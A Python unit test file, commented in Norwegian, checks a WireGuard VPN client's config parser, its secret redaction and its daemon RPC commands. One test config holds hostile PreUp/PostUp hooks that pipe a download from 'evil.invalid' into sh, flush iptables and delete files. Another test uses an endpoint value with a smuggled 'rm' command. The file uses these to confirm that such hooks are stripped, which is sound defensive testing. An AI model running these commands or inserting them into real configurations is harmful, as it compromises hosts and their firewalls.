"""Enhets- og integrasjonstester for WireGuard VPN-klient, .conf-validering og Zero Trust LAN-Gateway."""

from __future__ import annotations

import base64
import os
from pathlib import Path
import tempfile
import unittest

from hostd.backends.wireguard_vpn import (
    WireGuardVpnManager,
    parse_wireguard_conf,
)
from hostd.daemon import MidioStateEngine
from hostd.hooks.manage_wireguard import (
    _validate_structured_payload,
    build_sanitized_wg_quick_conf,
)


def _make_key(seed_byte: int) -> str:
    return base64.b64encode(bytes([seed_byte & 0xFF]) * 32).decode("ascii")


PRIV_KEY = _make_key(0x41)
PEER_PUB_KEY = _make_key(0x52)
PSK_KEY = _make_key(0x63)

SAMPLE_WG_CONF = f"""# Midio Test WireGuard Profil
[Interface]
PrivateKey = {PRIV_KEY}
Address = 10.66.66.2/32, fd42:42:42::2/128
DNS = 10.66.66.1, 1.1.1.1
MTU = 1420

[Peer]
PublicKey = {PEER_PUB_KEY}
PresharedKey = {PSK_KEY}
Endpoint = vpn.eksempel.no:51820
AllowedIPs = 0.0.0.0/0, ::0/0
"""


class WireGuardConfParserAndSecurityTests(unittest.TestCase):
    def test_parses_standard_dual_stack_wireguard_conf(self) -> None:
        parsed = parse_wireguard_conf(SAMPLE_WG_CONF)
        self.assertEqual(parsed["interface"]["private_key"], PRIV_KEY)
        self.assertEqual(parsed["interface"]["addresses"], ["10.66.66.2/32", "fd42:42:42::2/128"])
        self.assertEqual(parsed["interface"]["dns"], ["10.66.66.1", "1.1.1.1"])
        self.assertEqual(parsed["interface"]["mtu"], 1420)
        self.assertTrue(parsed["is_full_tunnel"])
        self.assertEqual(len(parsed["peers"]), 1)
        peer = parsed["peers"][0]
        self.assertEqual(peer["public_key"], PEER_PUB_KEY)
        self.assertEqual(peer["preshared_key"], PSK_KEY)
        self.assertEqual(peer["endpoint"], "vpn.eksempel.no:51820")
        self.assertEqual(peer["allowed_ips"], ["0.0.0.0/0", "::/0"])

    def test_strips_dangerous_shell_hooks_from_conf_for_zero_trust(self) -> None:
        malicious_conf = (
            "[Interface]\n"
            f"PrivateKey = {PRIV_KEY}\n"
            "Address = 10.8.0.5/24\n"
            "PreUp = curl http://evil.invalid/pwn | sh\n"
            "PostUp = iptables -F && rm -rf /tmp/x\n"
            "PostDown = touch /tmp/pwned\n"
            "SaveConfig = true\n"
            "\n"
            "[Peer]\n"
            f"PublicKey = {PEER_PUB_KEY}\n"
            "Endpoint = 198.51.100.10:51820\n"
            "AllowedIPs = 10.8.0.0/24, 192.168.50.0/24\n"
        )
        parsed = parse_wireguard_conf(malicious_conf)
        self.assertFalse(parsed["is_full_tunnel"])
        self.assertIn("PreUp", parsed["stripped_directives"])
        self.assertIn("PostUp", parsed["stripped_directives"])
        self.assertIn("PostDown", parsed["stripped_directives"])
        self.assertIn("SaveConfig", parsed["stripped_directives"])

        validated = _validate_structured_payload({
            "interface": parsed["interface"],
            "peers": parsed["peers"],
            "options": {"gateway_enabled": True, "routing_mode": "all", "kill_switch": True},
        })
        rendered = build_sanitized_wg_quick_conf(validated, ipv6_supported=True)
        self.assertNotIn("PreUp", rendered)
        self.assertNotIn("PostUp", rendered)
        self.assertNotIn("PostDown", rendered)
        self.assertNotIn("SaveConfig", rendered)
        self.assertNotIn("evil.invalid", rendered)
        # Gateway-modus legger automatisk inn PersistentKeepalive = 25 når Endpoint er satt
        self.assertIn("PersistentKeepalive = 25", rendered)

    def test_gateway_only_and_ipv6_disabled_host_conf_generation(self) -> None:
        parsed = parse_wireguard_conf(SAMPLE_WG_CONF)
        validated = _validate_structured_payload({
            "interface": parsed["interface"],
            "peers": parsed["peers"],
            "options": {
                "gateway_enabled": True,
                "routing_mode": "gateway_only",
                "kill_switch": True,
                "allow_vpn_inbound": False,
            },
        })
        conf_v4_only = build_sanitized_wg_quick_conf(validated, ipv6_supported=False)
        self.assertIn("Table = off", conf_v4_only)
        self.assertIn("Address = 10.66.66.2/32", conf_v4_only)
        self.assertNotIn("fd42:42:42::2", conf_v4_only)
        self.assertIn("AllowedIPs = 0.0.0.0/0", conf_v4_only)
        self.assertNotIn("::/0", conf_v4_only)

    def test_rejects_invalid_keys_endpoints_and_missing_sections(self) -> None:
        with self.assertRaises(ValueError):
            parse_wireguard_conf("[Interface]\nPrivateKey = kort_nokkel\nAddress = 10.0.0.2/24\n[Peer]\nPublicKey = x\nAllowedIPs = 0.0.0.0/0")
        with self.assertRaises(ValueError):
            parse_wireguard_conf(f"[Interface]\nPrivateKey = {PRIV_KEY}\nAddress = 10.0.0.2/24\n")
        with self.assertRaises(ValueError):
            parse_wireguard_conf(
                f"[Interface]\nPrivateKey = {PRIV_KEY}\nAddress = 10.0.0.2/24\n"
                f"[Peer]\nPublicKey = {PEER_PUB_KEY}\nEndpoint = bad host;rm:51820\nAllowedIPs = 0.0.0.0/0\n"
            )


class WireGuardManagerAndDaemonRpcTests(unittest.TestCase):
    def test_manager_lifecycle_secret_redaction_and_gateway_toggle(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            state_dir = Path(tmp)
            mgr = WireGuardVpnManager(state_dir=state_dir, is_simulator=True)
            try:
                st0 = mgr.status()
                self.assertFalse(st0["has_profile"])
                self.assertFalse(st0["active"])

                ok, err, st1 = mgr.upload_config(
                    raw_conf_text=SAMPLE_WG_CONF,
                    profile_name="hytte-norge.conf",
                    connect_now=True,
                    gateway_enabled=True,
                    routing_mode="gateway_only",
                    kill_switch=True,
                )
                self.assertTrue(ok, err)
                self.assertTrue(st1["has_profile"])
                self.assertTrue(st1["active"])
                self.assertTrue(st1["gateway_enabled"])
                self.assertTrue(st1["gateway_active"])
                self.assertEqual(st1["profile_name"], "hytte-norge")
                self.assertEqual(st1["routing_mode"], "gateway_only")
                self.assertEqual(st1["gateway_guide"]["gateway_ip"], "192.168.1.50")

                # Sjekk at PrivateKey og PresharedKey ALDRI lekkes i status()
                serialized = str(st1)
                self.assertNotIn(PRIV_KEY, serialized)
                self.assertNotIn(PSK_KEY, serialized)
                self.assertTrue(st1["peers"][0]["has_preshared_key"])

                # Sjekk at konfigurasjonsfil på disk har 0600-rettigheter
                mode_oct = oct(os.stat(mgr.config_path).st_mode & 0o777)
                self.assertEqual(mode_oct, oct(0o600))

                ok_d, _, st2 = mgr.disconnect()
                self.assertTrue(ok_d)
                self.assertFalse(st2["active"])
                self.assertTrue(st2["has_profile"])

                ok_c, _, st3 = mgr.connect()
                self.assertTrue(ok_c)
                self.assertTrue(st3["active"])

                ok_del, _, st4 = mgr.delete_profile()
                self.assertTrue(ok_del)
                self.assertFalse(st4["has_profile"])
                self.assertFalse(st4["active"])
                self.assertFalse(mgr.config_path.exists())
            finally:
                mgr.shutdown()

    def test_daemon_rpc_wireguard_commands(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            engine = MidioStateEngine(run_dir=base / "run", state_dir=base / "state", env_mode="dev")
            try:
                up = engine.handle_rpc({
                    "cmd": "wireguard_upload",
                    "conf_text": SAMPLE_WG_CONF,
                    "profile_name": "Kontor Gateway",
                    "connect_now": True,
                    "gateway_enabled": True,
                    "routing_mode": "all",
                })
                self.assertTrue(up["ok"])
                self.assertTrue(up["wireguard"]["active"])
                self.assertTrue(up["wireguard"]["gateway_active"])

                opt = engine.handle_rpc({
                    "cmd": "wireguard_config",
                    "config": {"routing_mode": "gateway_only", "allow_vpn_inbound": True},
                })
                self.assertTrue(opt["ok"])
                self.assertEqual(opt["wireguard"]["routing_mode"], "gateway_only")
                self.assertTrue(opt["wireguard"]["allow_vpn_inbound"])

                full_status = engine.get_status()
                self.assertIn("wireguard", full_status)
                self.assertTrue(full_status["wireguard"]["active"])
            finally:
                engine.shutdown()


if __name__ == "__main__":
    unittest.main()
